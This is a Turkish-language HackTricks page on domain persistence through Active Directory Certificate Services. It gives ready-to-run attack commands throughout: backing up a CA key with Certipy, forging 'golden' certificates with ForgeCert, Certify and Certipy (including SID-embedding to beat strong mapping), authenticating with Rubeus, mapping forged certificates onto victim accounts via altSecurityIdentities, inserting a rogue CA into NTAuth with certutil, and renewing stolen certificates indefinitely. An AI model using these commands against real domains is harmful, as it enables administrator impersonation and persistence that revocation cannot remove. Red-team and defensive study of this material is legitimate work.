# <span class="translation-source-anchor" id="ad-cs-domain-persistence"></span>AD CS Etki Alanı Kalıcılığı

{{#include ../../../banners/hacktricks-training.md}}

**Bu, [https://www.specterops.io/assets/resources/Certified_Pre-Owned.pdf](https://www.specterops.io/assets/resources/Certified_Pre-Owned.pdf) kapsamında paylaşılan etki alanı kalıcılığı tekniklerinin özetidir.** Daha fazla ayrıntı için burayı inceleyin.<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="forging-certificates-with-stolen-ca-certificates-golden-certificate---dpersist1"></span>Çalınan CA Sertifikalarıyla Sertifika Sahteciliği (Golden Certificate) - DPERSIST1

Bir sertifikanın CA sertifikası olduğunu nasıl anlayabilirsiniz?

Bir sertifikanın CA sertifikası olduğu, aşağıdaki koşulların birkaçı karşılanıyorsa belirlenebilir:<sup>[[5]](#references)</sup>

- Sertifika, özel anahtarı makinenin DPAPI'si veya işletim sistemi destekliyorsa TPM/HSM gibi donanımlar tarafından korunan CA sunucusunda saklanır.
- Sertifikanın Issuer ve Subject alanlarının her ikisi de CA'nın ayırt edici adıyla eşleşir.
- Yalnızca CA sertifikalarında bir "CA Version" uzantısı bulunur.
- Sertifikada Extended Key Usage (EKU) alanları bulunmaz.

Bu sertifikanın özel anahtarını dışa aktarmak için CA sunucusunda yerleşik grafik kullanıcı arayüzü üzerinden `certsrv.msc` aracını kullanmak desteklenen yöntemdir. Bununla birlikte, bu sertifika sistemde saklanan diğer sertifikalardan farklı değildir; bu nedenle çıkarma işlemi için [THEFT2 tekniği](certificate-theft.md#user-certificate-theft-via-dpapi-theft2) gibi yöntemler kullanılabilir.

Sertifika ve özel anahtar, Certipy kullanılarak aşağıdaki komutla da edinilebilir:<sup>[[2]](#references)</sup>

```bash
certipy ca 'corp.local/administrator@ca.corp.local' -hashes :123123.. -backup
```

CA sertifikası ve özel anahtarı `.pfx` biçiminde edinildikten sonra, [ForgeCert](https://github.com/GhostPack/ForgeCert) gibi araçlar geçerli sertifikalar oluşturmak için kullanılabilir:

```bash
# Generating a new certificate with ForgeCert
ForgeCert.exe --CaCertPath ca.pfx --CaCertPassword Password123! --Subject "CN=User" --SubjectAltName localadmin@theshire.local --NewCertPath localadmin.pfx --NewCertPassword Password123!

# Generating a new certificate with certipy
certipy forge -ca-pfx CORP-DC-CA.pfx -upn administrator@corp.local -subject 'CN=Administrator,CN=Users,DC=CORP,DC=LOCAL'

# Authenticating using the new certificate with Rubeus
Rubeus.exe asktgt /user:localdomain /certificate:C:\ForgeCert\localadmin.pfx /password:Password123!

# Authenticating using the new certificate with certipy
certipy auth -pfx administrator_forged.pfx -dc-ip 172.16.126.128
```

> [!WARNING]
> Sertifika sahteciliği hedefi olan kullanıcının etkin olması ve işlemin başarılı olması için Active Directory'de kimlik doğrulaması yapabilmesi gerekir. krbtgt gibi özel hesaplar için sahte sertifika oluşturmak işe yaramaz.

Bu sahte sertifika, belirtilen bitiş tarihine kadar ve **kök CA sertifikası geçerli olduğu sürece** (genellikle 5 ila **10+ yıl**) **geçerli** olur. **makineler** için de geçerlidir; bu nedenle **S4U2Self** ile birlikte kullanıldığında saldırgan, CA sertifikası geçerli olduğu sürece **etki alanındaki herhangi bir makinede kalıcılığını sürdürebilir** .\
Üstelik bu yöntemle **oluşturulan sertifikalar** , CA bunlardan haberdar olmadığından **iptal edilemez** .

### <span class="translation-source-anchor" id="operating-under-strong-certificate-mapping-enforcement-2025"></span>Güçlü Sertifika Eşleştirme Zorlaması altında çalışma (2025 ve sonrası)

11 Şubat 2025'ten itibaren (KB5014754 dağıtımının ardından), etki alanı denetleyicileri sertifika eşlemeleri için varsayılan olarak **Tam Zorlama** moduna geçer. Uygulamada bu, sahte sertifikalarınızın aşağıdakilerden birini yapması gerektiği anlamına gelir:

- Hedef hesaba güçlü bir bağ içermesi (örneğin SID güvenlik uzantısı) veya
- Hedef nesnenin `altSecurityIdentities` özniteliğinde güçlü ve açık bir eşlemeyle birlikte kullanılması.<sup>[[1]](#references)</sup>

Kalıcılık için güvenilir bir yöntem, çalınan Enterprise CA'ya zincirlenen sahte bir sertifika oluşturmak ve ardından kurbanın sorumlu hesabına güçlü, açık bir eşleme eklemektir:

```powershell
# Example: map a forged cert to a target account using Issuer+Serial (strong mapping)
$Issuer  = 'DC=corp,DC=local,CN=CORP-DC-CA'           # reverse DN format expected by AD
$SerialR = '1200000000AC11000000002B'                  # serial in reversed byte order
$Map     = "X509:<I>$Issuer<SR>$SerialR"             # strong mapping format
Set-ADUser -Identity 'victim' -Add @{altSecurityIdentities=$Map}
```

Notlar
- SID güvenlik uzantısı içeren sahte sertifikalar oluşturabiliyorsanız bunlar Tam Zorlama altında bile örtük olarak eşlenir. Aksi takdirde güçlü açık eşlemeleri tercih edin. Açık eşlemeler hakkında daha fazla bilgi için [account-persistence](account-persistence.md) sayfasına bakın.
- Sertifika iptali burada savunmaya yardımcı olmaz: sahte sertifikalar CA veritabanında bilinmez ve bu nedenle iptal edilemez.

#### <span class="translation-source-anchor" id="full-enforcement-compatible-forging-sid-aware"></span>Tam Zorlama ile uyumlu sahte sertifika oluşturma (SID farkındalıklı)

Güncellenen araçlar SID’yi doğrudan eklemenize olanak tanır; böylece DC’ler zayıf eşlemeleri reddetse bile altın sertifikalar kullanılabilir:<sup>[[3]](#references)</sup>

```bash
# Certify 2.0 integrates ForgeCert and can embed SID
Certify.exe forge --ca-pfx CORP-DC-CA.pfx --ca-pass Password123! \
  --upn administrator@corp.local --sid S-1-5-21-1111111111-2222222222-3333333333-500 \
  --outfile administrator_sid.pfx

# Certipy also supports SID in forged certs
certipy forge -ca-pfx CORP-DC-CA.pfx -upn administrator@corp.local \
  -sid S-1-5-21-1111111111-2222222222-3333333333-500 -out administrator_sid.pfx
```

SID’yi ekleyerek, izleniyor olabilecek `altSecurityIdentities` özniteliğine dokunmak zorunda kalmadan güçlü eşleme denetimlerini karşılayabilirsiniz.

## <span class="translation-source-anchor" id="trusting-rogue-ca-certificates---dpersist2"></span>Sahte CA Sertifikalarına Güvenme - DPERSIST2

`NTAuthCertificates` nesnesi, Active Directory’nin (AD) kullandığı `cacertificate` özniteliğinde bir veya daha fazla **CA sertifikası** içerecek şekilde tanımlanmıştır. **Etki alanı denetleyicisinin** doğrulama işlemi, kimlik doğrulaması yapılan **sertifikanın** Veren alanında belirtilen **CA** ile eşleşen bir girdi olup olmadığını `NTAuthCertificates` nesnesinde denetlemeyi içerir. Eşleşme bulunursa kimlik doğrulama devam eder.<sup>[[5]](#references)</sup>

Saldırgan, bu AD nesnesi üzerinde denetime sahipse, kendi imzaladığı bir CA sertifikasını `NTAuthCertificates` nesnesine ekleyebilir. Normalde, yalnızca **orman kök etki alanındaki** **Kurumsal Yöneticiler** grubunun üyelerine ve **Etki Alanı Yöneticilerine** ya da **Yöneticilere** bu nesneyi değiştirme izni verilir. `NTAuthCertificates` nesnesini, `certutil.exe -dspublish -f C:\Temp\CERT.crt NTAuthCA` komutuyla `certutil.exe` kullanarak veya [**PKI Sağlık Aracı**](https://docs.microsoft.com/en-us/troubleshoot/windows-server/windows-security/import-third-party-ca-to-enterprise-ntauth-store#method-1---import-a-certificate-by-using-the-pki-health-tool)'nı kullanarak düzenleyebilirler.

Bu teknik için yararlı olabilecek diğer komutlar:

```bash
# Add/remove and inspect the Enterprise NTAuth store
certutil -enterprise -f -AddStore NTAuth C:\Temp\CERT.crt
certutil -enterprise -viewstore NTAuth
certutil -enterprise -delstore NTAuth <Thumbprint>

# (Optional) publish into AD CA containers to improve chain building across the forest
certutil -dspublish -f C:\Temp\CERT.crt RootCA          # CN=Certification Authorities
certutil -dspublish -f C:\Temp\CERT.crt CA               # CN=AIA
```

Bu özellik, dinamik olarak sertifika oluşturmak için daha önce açıklanan ForgeCert yöntemiyle birlikte kullanıldığında özellikle önem kazanır.

> 2025 sonrası eşleme hususları: sahte bir CA'yı NTAuth'a eklemek yalnızca veren CA'ya güven tesis eder. DC’ler **Tam Zorlama** modundayken oturum açmak için yaprak sertifikaları kullanabilmek üzere, yaprak sertifika ya SID güvenlik uzantısını içermeli ya da hedef nesnede güçlü ve açık bir eşleme bulunmalıdır (örneğin, `altSecurityIdentities` içinde Veren+Seri). Bkz. {{#ref}}account-persistence.md{{#endref}}.

## <span class="translation-source-anchor" id="malicious-misconfiguration---dpersist3"></span>Kötü Amaçlı Yanlış Yapılandırma - DPERSIST3

AD CS bileşenlerinin **güvenlik tanımlayıcılarını değiştirme** yoluyla **kalıcılık** sağlama fırsatları oldukça fazladır. "[Etki Alanı Yükseltme](domain-escalation.md)" bölümünde açıklanan değişiklikler, yükseltilmiş erişime sahip bir saldırgan tarafından kötü amaçla uygulanabilir. Buna, aşağıdakiler gibi hassas bileşenlere "denetim hakları" (ör. WriteOwner/WriteDACL vb.) eklenmesi dahildir:<sup>[[5]](#references)</sup>

- **CA sunucusunun AD bilgisayar nesnesi**
- **CA sunucusunun RPC/DCOM sunucusu**
- **`CN=Public Key Services,CN=Services,CN=Configuration,DC=<DOMAIN>,DC=<COM>`** içindeki tüm **alt AD nesneleri veya kapsayıcıları** (örneğin Sertifika Şablonları kapsayıcısı, Sertifika Yetkilileri kapsayıcısı, NTAuthCertificates nesnesi vb.)
- Kuruluş tarafından CA veya şablon denetim hakları açıkça devredilen **AD grupları** . Yerleşik Cert Publishers grubu, AD'deki kullanıcı nesnelerine sertifika yayımlama yetkisine sahiptir; yalnızca gruba üye olmak CA veya şablon denetimi ya da kayıt hakları vermez. İlgili CA ve şablon izinlerini ayrı ayrı kontrol edin. [Microsoft'un Cert Publishers açıklamasına](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/understand-security-identifiers) ve [sertifika şablonu izinlerine](https://learn.microsoft.com/en-us/intune/configmgr/protect/plan-design/planning-for-certificate-template-permissions) bakın.

Kötü amaçlı bir uygulama örneğinde, etki alanında **yükseltilmiş izinlere** sahip bir saldırgan, varsayılan **`User`** sertifika şablonuna **`WriteOwner`** iznini ekleyebilir ve bu hakkın sorumlusu olarak kendisini belirleyebilir. Bunu istismar etmek için saldırgan önce **`User`** şablonunun sahipliğini üzerine alır. Ardından, kullanıcıların istekte Subject Alternative Name belirtmesine olanak tanımak için şablondaki **`mspki-certificate-name-flag`** değeri **1** olarak ayarlanarak **`ENROLLEE_SUPPLIES_SUBJECT`** etkinleştirilir. Daha sonra saldırgan **şablonu** kullanarak **sertifika kaydı** yapabilir, alternatif ad olarak bir **etki alanı yöneticisinin** adını seçebilir ve elde ettiği sertifikayı DA olarak kimlik doğrulaması için kullanabilir.

Saldırganların etki alanında uzun süreli kalıcılık sağlamak için ayarlayabileceği pratik seçenekler (ayrıntılar ve tespit yöntemleri için {{#ref}}domain-escalation.md{{#endref}}):

- İstek sahiplerinden SAN alınmasına izin veren CA ilkesi bayrakları (ör. `EDITF_ATTRIBUTESUBJECTALTNAME2` etkinleştirme). Bu, ESC1 benzeri yolların istismar edilebilir kalmasını sağlar.
- Kimlik doğrulamayı destekleyen sertifika verilmesine izin veren şablon DACL'si veya ayarları (ör. Client Authentication EKU ekleme, `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` etkinleştirme).
- Savunmacıların temizleme girişiminde bulunması hâlinde kötü amaçlı sertifika verenleri sürekli yeniden eklemek için `NTAuthCertificates` nesnesinin veya CA kapsayıcılarının denetimini ele geçirme.

> [!TIP]
> KB5014754 sonrasında güvenliği güçlendirilmiş ortamlarda, bu yanlış yapılandırmaları açık güçlü eşlemelerle (`altSecurityIdentities`) birlikte kullanmak, DC'ler güçlü eşlemeyi zorunlu kılsa bile verdiğiniz veya sahte olarak oluşturduğunuz sertifikaların kullanılabilir kalmasını sağlar.

### <span class="translation-source-anchor" id="certificate-renewal-abuse-esc14-for-persistence"></span>Kalıcılık için sertifika yenileme istismarı (ESC14)

Kimlik doğrulamayı destekleyen bir sertifikayı (veya Enrollment Agent sertifikasını) ele geçirirseniz, veren şablon yayımlanmaya devam ettiği ve CA'nız veren sertifika zincirine hâlâ güvendiği sürece sertifikayı **süresiz olarak yenileyebilirsiniz** . Yenileme, özgün kimlik bağlarını korurken geçerlilik süresini uzatır; şablon düzeltilmedikçe veya CA yeniden yayımlanmadıkça saldırganı sistemden çıkarmak zorlaşır.<sup>[[4]](#references)</sup>

```bash
# Renew a stolen user cert to extend validity
certipy req -ca CORP-DC-CA -template User -pfx stolen_user.pfx -renew -out user_renewed_2026.pfx

# Renew an on-behalf-of cert issued via an Enrollment Agent
certipy req -ca CORP-DC-CA -on-behalf-of 'CORP/victim' -pfx agent.pfx -renew -out victim_renewed.pfx
```

Etki alanı denetleyicileri **Tam Zorlama** modundaysa, yenilenen yaprak sertifikanın `altSecurityIdentities` alanına dokunmadan güçlü şekilde eşlenmeye devam etmesi için `-sid <victim SID>` ekleyin (veya SID güvenlik uzantısını hâlâ içeren bir şablon kullanın). CA yönetici haklarına sahip saldırganlar, kendilerine sertifika vermeden önce yenilenen sertifikaların geçerlilik süresini uzatmak için `policy\RenewalValidityPeriodUnits` değerini de değiştirebilir.<sup>[[2]](#references)[[4]](#references)</sup>


## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Microsoft KB5014754 – Windows etki alanı denetleyicilerinde sertifika tabanlı kimlik doğrulama değişiklikleri (zorlama takvimi ve güçlü eşlemeler)](https://support.microsoft.com/en-au/topic/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers-ad2c23b0-15d8-4340-a468-4d4f3b188f16)
- [2] [Certipy – Komut başvurusu ve forge/auth kullanımı](https://github.com/ly4k/Certipy/wiki/08-%E2%80%90-Command-Reference)
- [3] [SpecterOps – Certify 2.0 (SID desteği içeren tümleşik forge)](https://specterops.io/blog/2025/08/11/certify-2-0/)
- [4] [ESC14 yenileme istismarına genel bakış](https://www.adcs-security.com/attacks/esc14)
- [5] [SpecterOps – Sertifikalı ve Sahipli: Active Directory Certificate Services'ın Kötüye Kullanımı](https://www.specterops.io/assets/resources/Certified_Pre-Owned.pdf)

{{#include ../../../banners/hacktricks-training.md}}
